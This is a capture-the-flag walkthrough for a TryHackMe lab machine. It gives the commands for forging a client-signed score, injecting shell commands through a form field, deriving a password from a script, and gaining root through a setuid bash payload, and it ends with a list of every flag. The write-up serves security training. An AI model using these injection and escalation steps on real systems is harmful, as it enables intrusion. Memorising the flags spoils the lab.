# SQ1: The Unwinnable Game (Cypher Creek)

| | |
|---|---|
| **Platform** | TryHackMe |
| **Category** | Boot 2 Root |
| **Difficulty** | Easy |
| **Target** | `<TARGET_IP>` |
| **Flags** | 5 |

---

## Scenario

Five people from Wareville take a quiet month off in a cabin in Cypher Creek. Over coffee, Sheriff Hashley explains that the town's files were locked up in a ransomware incident five years ago. A portal in the square claims the files can be recovered by beating "the Yeti's game". Nobody has ever won.

**Objective:** Recover the town's files, get onto the machine behind the portal, and find out who is really running it.

**Rules of engagement**

- Scope: the single target box, over VPN.
- Flag format: `THM{...}`
- No wordlists, external services, or brute-force attacks are needed. Password spraying is out of scope.

---

## Attack Chain Overview

```
Client-side HMAC key → forged win → session cookie → command injection
→ relay shell → keygen-derived password → operator (su) → root-owned runner → root
```

---

## 1. Enumeration

Set the target and run a full port scan:

```bash
export IP=<TARGET_IP>
ping -c 3 $IP
nmap -p- --min-rate 5000 -T4 $IP -oN allports.txt
```

Two ports are open: **22 (SSH)** and **31337**.

A service scan run straight after the fast scan may report 31337 as `filtered`. Confirm with a slower TCP connect scan:

```bash
nmap -sT -Pn -p 31337 -T2 $IP
curl -v http://$IP:31337/
```

The page is a Flask/Werkzeug app titled **"The Yeti's Ransom Portal"**. It loads `/static/game.js` and `/static/sha256.js`.

---

## 2. Forging the Win (Question 1)

Download the client-side scripts:

```bash
curl -s http://$IP:31337/static/game.js -o game.js
curl -s http://$IP:31337/static/sha256.js -o sha256.js
```

`game.js` contains the signing key and posts a signed score to the server:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

The server checks a signature, but the key lives in the browser, so anyone can sign any score.

Confirm that the HMAC implementation in `sha256.js` is standard by computing the same value two ways:

```bash
node -e 'eval(require("fs").readFileSync("sha256.js","utf8") + "; console.log(hmacSha256Hex(\"yeti-loves-round-numbers\", \"1000\"))")'
echo -n "1000" | openssl dgst -sha256 -hmac "yeti-loves-round-numbers"
```

Both print:

```
ab3e51fd9eba1914ebb987efca383ef029b2d80eddebd9a80cedb7f247bddba0
```

Submit the forged score and save the session cookie with `-c`:

```bash
curl -s -c cookies.txt -X POST http://$IP:31337/api/score \
  -H "Content-Type: application/json" \
  -d '{"score":1000,"sig":"ab3e51fd9eba1914ebb987efca383ef029b2d80eddebd9a80cedb7f247bddba0"}'
```

The response includes `"won": true`. The win is stored in the Flask session cookie, so send it back with `-b` to reach the vault:

```bash
curl -s -b cookies.txt http://$IP:31337/vault
```

**Question 1 flag:** `THM{never_trust_a_client_side_scoreboard}` (found on the vault page)

---

## 3. Command Injection (Foothold)

The vault form POSTs a `household` value to `/api/recover`. Without the session cookie the endpoint returns `not authorized`. With it, the value is passed to `/opt/cypher-stream/recover.sh`.

Test with a shell command. `--data-urlencode` keeps the special characters intact:

```bash
curl -s -b cookies.txt -X POST http://$IP:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn;echo TEST"
```

`TEST` appears on its own line, so the input reaches a shell.

Define a helper function to keep each command short:

```bash
run() { curl -s -b cookies.txt -X POST http://$IP:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=x;$1" | python3 -c 'import sys,json; print(json.load(sys.stdin)["output"])'; }

run "id; whoami; hostname; echo done"
```

Expected output: `uid=1001(relay)` and hostname `tryhackme-2404`.

> **Note:** Redirections such as `2>&1` and complex quoting broke the wrapper. Keep one simple command per request.

---

## 4. Relay Foothold (Question 2)

```bash
run "grep -rl 'THM{' /home/relay /opt/cypher-stream /var/www 2>/dev/null; echo done"
run "cat /home/relay/user.txt; echo done"
```

**Question 2 flag:** `THM{the_stream_gives_up_its_files}`

---

## 5. The Relay's Notes (Question 3)

```bash
run "ls -la /opt/cypher-stream; echo done"
run "cat /opt/cypher-stream/flag_enum.txt; echo done"
```

The directory contains `flag_enum.txt`, `keygen.py`, `recover.sh`, `relay-maintenance-runner.py`, and a `queue/` folder of `.enc` bundles.

**Question 3 flag:** `THM{the_key_was_hiding_in_the_comments}`

---

## 6. Deriving the Operator Password

`keygen.py` builds the operator password from the hostname and a fixed salt:

```python
digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
return digest[:16]
```

Check the exact hostname Python sees, then run the script:

```bash
run "python3 -c 'import socket; print(repr(socket.gethostname()))'; echo done"
run "python3 /opt/cypher-stream/keygen.py; echo done"
```

Output: `88986b5ea2e6d9c5`

---

## 7. Lateral Movement to `operator`

SSH only accepts keys for this account, so password login fails. `su` accepts the password through a pseudo-terminal:

```bash
run "(sleep 2; echo 88986b5ea2e6d9c5) | script -qc 'su operator -c id' /dev/null; echo done"
```

Expected: `uid=1002(operator)`.

> The `sleep 2` matters. Without it, the password can arrive before the prompt and `su` fails with `Authentication failure`.

Read the operator's files:

```bash
run "(sleep 2; echo 88986b5ea2e6d9c5) | script -qc \"su operator -c 'cat /home/operator/operator.txt; echo; cat /home/operator/README'\" /dev/null; echo done"
```

**Question 4 flag:** `THM{same_recipe_every_time}`

The README states that the operator has no sudo, and that any file dropped into `maintenance/` runs as root within seconds.

---

## 8. Root via the Maintenance Runner

`relay-maintenance-runner.py` runs as root. It executes every regular file in `/home/operator/maintenance` that is owned by `operator`, then deletes it. The directory is `drwx------ operator`, so the payload file must be written as `operator`.

The runner only executes the file, so the payload must perform the setuid step itself. Encode it locally:

```bash
echo -n 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' | base64
```

Write the file as `operator`, replacing `<B64>` with the encoded output:

```bash
run "(sleep 2; echo 88986b5ea2e6d9c5) | script -qc \"su operator -c 'echo <B64> | base64 -d > /home/operator/maintenance/x.sh'\" /dev/null; echo done"
```

Wait for the runner, then run the copy with `-p` so the effective UID is preserved:

```bash
run "sleep 8; ls -la /tmp/rootbash; echo done"
run "/tmp/rootbash -p -c 'id; cat /root/root.txt'; echo done"
```

Expected: `euid=0(root)` and the root flag.

**Question 5 flag:** `THM{the_yeti_trusted_too_soon}`

---

## Conclusion

Cypher Creek chains a client-side trust mistake into full compromise of the box. Each stage depends on the one before it:

1. **The game trusts the browser.** The score signing key ships in `game.js`, so the server's "did you win?" check can be forged.
2. **The win creates a session, and the session unlocks a feature.** The recovery endpoint is only reachable with that session, so forging the win also grants access to the injectable code.
3. **User input reaches a shell.** The `household` value is passed to a script without sanitisation, giving code execution as `relay`.
4. **Secrets are derivable, not hidden.** The operator password is a hash of the hostname and a salt, both of which live on the box.
5. **Privileged automation trusts a writable directory.** A root process executes files from a directory the operator controls, which turns operator access into root.

---

## Lessons Learned

- **Never place signing keys or validation logic where the client can read them.** Server-side checks are only meaningful when the secret stays on the server.
- **Treat any user-supplied value that reaches a shell as code.** Pass arguments as a list rather than building a command string.
- **Don't derive credentials from values an attacker can read**, such as the hostname and a salt stored next to the code.
- **Privileged processes should not act on files in directories that less-privileged users can write to.** Check ownership and sticky-bit rules before a root process consumes a file.

---

## Flags Summary

| # | Question | Flag |
|---|----------|------|
| 1 | Forged win / vault | `THM{never_trust_a_client_side_scoreboard}` |
| 2 | Relay user flag | `THM{the_stream_gives_up_its_files}` |
| 3 | Relay notes | `THM{the_key_was_hiding_in_the_comments}` |
| 4 | Operator flag | `THM{same_recipe_every_time}` |
| 5 | Root flag | `THM{the_yeti_trusted_too_soon}` |
